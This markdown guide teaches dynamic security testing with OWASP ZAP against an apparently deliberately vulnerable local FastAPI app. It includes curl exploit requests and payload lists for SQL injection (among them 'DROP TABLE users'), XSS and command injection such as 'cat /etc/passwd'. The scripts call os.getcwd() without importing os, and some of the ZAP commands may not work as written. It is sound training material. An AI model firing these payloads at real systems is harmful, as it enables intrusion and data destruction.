# DAST Testing Guide with OWASP ZAP

## Overview
This guide demonstrates Dynamic Application Security Testing (DAST) using OWASP ZAP on our deliberately vulnerable FastAPI application.

## What is DAST?
Dynamic Application Security Testing (DAST) is a security testing methodology that analyzes applications while they are running in production or staging environments. Unlike SAST (Static Analysis), DAST tests the application from the outside, simulating real-world attacks.

## Key DAST Concepts

### 1. **Discovery & Crawling**
- **Spider/Crawler**: Automatically discovers all accessible pages and endpoints
- **Site Map**: Creates a complete map of the application structure
- **Parameter Discovery**: Identifies input fields, URLs, and API endpoints

### 2. **Attack Vectors**
- **SQL Injection**: Testing database query vulnerabilities
- **XSS (Cross-Site Scripting)**: Testing script injection vulnerabilities
- **Authentication Bypass**: Testing login and access control
- **File Upload**: Testing unsafe file upload vulnerabilities
- **Command Injection**: Testing remote code execution
- **Information Disclosure**: Testing data exposure vulnerabilities

### 3. **Vulnerability Assessment**
- **Active Scanning**: Sending malicious payloads to test responses
- **Passive Scanning**: Analyzing responses for security issues
- **Manual Testing**: Interactive testing with custom payloads

## Our Vulnerable Application

### Vulnerabilities Included:
1. **SQL Injection** (`/login`, `/search`)
2. **XSS** (`/search`, `/api/reflected-xss`, `/api/stored-xss`)
3. **IDOR** (`/user/{user_id}`)
4. **File Upload** (`/upload`)
5. **RCE** (`/api/execute`)
6. **Information Disclosure** (`/api/config`, `/api/users`, `/api/sensitive-data`)
7. **Weak Authentication** (`/api/weak-auth`)
8. **SSRF** (`/api/ssrf`)

## Setting Up OWASP ZAP

### Option 1: Docker (Recommended)
```bash
# Pull ZAP Docker image
docker pull owasp/zap2docker-stable

# Run ZAP in daemon mode
docker run -v $(pwd):/zap/wrk/:rw -t owasp/zap2docker-stable zap-baseline.py \
  -t http://localhost:8080 \
  -J zap-report.json \
  -m 10
```

### Option 2: Desktop Application
1. Download ZAP from https://www.zaproxy.org/
2. Install and launch ZAP Desktop
3. Configure target URL: `http://localhost:8080`

## Step-by-Step DAST Testing Process

### Phase 1: Discovery & Crawling

#### 1.1 Manual Crawling
```bash
# Start the vulnerable application
python app.py

# Access the application
curl http://localhost:8080
```

#### 1.2 Automated Crawling with ZAP
```bash
# Run ZAP spider to discover all pages
docker run -v $(pwd):/zap/wrk/:rw -t owasp/zap2docker-stable zap-spider.py \
  -t http://localhost:8080 \
  -m 10
```

### Phase 2: Active Scanning

#### 2.1 SQL Injection Testing
```bash
# Test SQL injection in login
curl -X POST http://localhost:8080/login \
  -d "username=admin' --&password=anything"

# Test SQL injection in search
curl "http://localhost:8080/search?q=' UNION SELECT 1,2,3,4 --"
```

#### 2.2 XSS Testing
```bash
# Test reflected XSS
curl -X POST http://localhost:8080/api/reflected-xss \
  -d "name=<script>alert('XSS')</script>"

# Test stored XSS
curl -X POST http://localhost:8080/api/stored-xss \
  -d "title=Test&content=<script>alert('Stored XSS')</script>"
```

#### 2.3 Command Injection Testing
```bash
# Test RCE
curl -X POST http://localhost:8080/api/execute \
  -d "command=whoami"

curl -X POST http://localhost:8080/api/execute \
  -d "command=ls -la"
```

### Phase 3: Vulnerability Assessment

#### 3.1 Information Disclosure
```bash
# Test config exposure
curl http://localhost:8080/api/config

# Test user data exposure
curl http://localhost:8080/api/users

# Test sensitive data exposure
curl http://localhost:8080/api/sensitive-data
```

#### 3.2 Access Control Testing
```bash
# Test IDOR
curl http://localhost:8080/user/1
curl http://localhost:8080/user/2

# Test weak authentication
curl "http://localhost:8080/api/weak-auth?username=admin&password=admin"
```

## ZAP Automation Scripts

### 1. Baseline Scan
```python
#!/usr/bin/env python3
# baseline_scan.py

import subprocess
import json
import time

def run_baseline_scan(target_url):
    """Run ZAP baseline scan"""
    cmd = [
        "docker", "run", "-v", f"{os.getcwd()}:/zap/wrk/:rw", "-t",
        "owasp/zap2docker-stable", "zap-baseline.py",
        "-t", target_url,
        "-J", "zap-report.json",
        "-m", "10"
    ]
    
    print(f"Running baseline scan on {target_url}")
    result = subprocess.run(cmd, capture_output=True, text=True)
    
    if result.returncode == 0:
        print("✅ Baseline scan completed successfully")
        return True
    else:
        print(f"❌ Baseline scan failed: {result.stderr}")
        return False

if __name__ == "__main__":
    run_baseline_scan("http://localhost:8080")
```

### 2. Full Scan
```python
#!/usr/bin/env python3
# full_scan.py

import subprocess
import json
import time

def run_full_scan(target_url):
    """Run ZAP full scan with active scanning"""
    # Spider scan
    spider_cmd = [
        "docker", "run", "-v", f"{os.getcwd()}:/zap/wrk/:rw", "-t",
        "owasp/zap2docker-stable", "zap-spider.py",
        "-t", target_url,
        "-m", "10"
    ]
    
    print("🕷️ Running spider scan...")
    subprocess.run(spider_cmd, capture_output=True)
    
    # Active scan
    active_cmd = [
        "docker", "run", "-v", f"{os.getcwd()}:/zap/wrk/:rw", "-t",
        "owasp/zap2docker-stable", "zap-active-scan.py",
        "-t", target_url,
        "-m", "10"
    ]
    
    print("🔍 Running active scan...")
    subprocess.run(active_cmd, capture_output=True)
    
    # Generate report
    report_cmd = [
        "docker", "run", "-v", f"{os.getcwd()}:/zap/wrk/:rw", "-t",
        "owasp/zap2docker-stable", "zap-cli", "report",
        "-o", "zap-full-report.html",
        "-f", "html"
    ]
    
    print("📊 Generating report...")
    subprocess.run(report_cmd, capture_output=True)

if __name__ == "__main__":
    run_full_scan("http://localhost:8080")
```

## Expected DAST Findings

### High Severity
1. **SQL Injection** in `/login` endpoint
2. **Remote Code Execution** in `/api/execute`
3. **Information Disclosure** in `/api/config` and `/api/sensitive-data`

### Medium Severity
1. **Cross-Site Scripting (XSS)** in search functionality
2. **Insecure Direct Object Reference (IDOR)** in user endpoints
3. **Weak Authentication** in `/api/weak-auth`

### Low Severity
1. **Missing Security Headers**
2. **Information Disclosure** in error messages
3. **Directory Listing** (if applicable)

## Custom Payload Testing

### SQL Injection Payloads
```python
sql_payloads = [
    "' OR '1'='1",
    "' UNION SELECT 1,2,3,4 --",
    "admin' --",
    "' OR 1=1 --",
    "'; DROP TABLE users; --"
]
```

### XSS Payloads
```python
xss_payloads = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "javascript:alert('XSS')",
    "<svg onload=alert('XSS')>",
    "';alert('XSS');//"
]
```

### Command Injection Payloads
```python
rce_payloads = [
    "whoami",
    "ls -la",
    "cat /etc/passwd",
    "pwd",
    "id",
    "uname -a"
]
```

## Integration with CI/CD

### GitHub Actions Example
```yaml
name: DAST Security Scan
on: [push, pull_request]

jobs:
  dast-scan:
    runs-on: ubuntu-latest
    steps:
    - uses: actions/checkout@v2
    
    - name: Start vulnerable app
      run: |
        pip install -r requirements.txt
        python app.py &
        sleep 10
    
    - name: Run ZAP baseline scan
      run: |
        docker run -v $(pwd):/zap/wrk/:rw -t owasp/zap2docker-stable zap-baseline.py \
          -t http://localhost:8080 \
          -J zap-report.json \
          -m 10
    
    - name: Upload scan results
      uses: actions/upload-artifact@v2
      with:
        name: zap-results
        path: zap-report.json
```

## Next Steps for CodeGuardAI

1. **Automated ZAP Integration**: Integrate ZAP into your CI/CD pipeline
2. **Custom Rule Engine**: Create custom rules for specific vulnerabilities
3. **AI-Powered Analysis**: Use AI to analyze scan results and provide actionable insights
4. **False Positive Reduction**: Implement ML models to reduce false positives
5. **Compliance Reporting**: Generate compliance reports for various standards

## Resources

- [OWASP ZAP Documentation](https://www.zaproxy.org/docs/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [ZAP API Documentation](https://www.zaproxy.org/docs/api/)
- [Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) 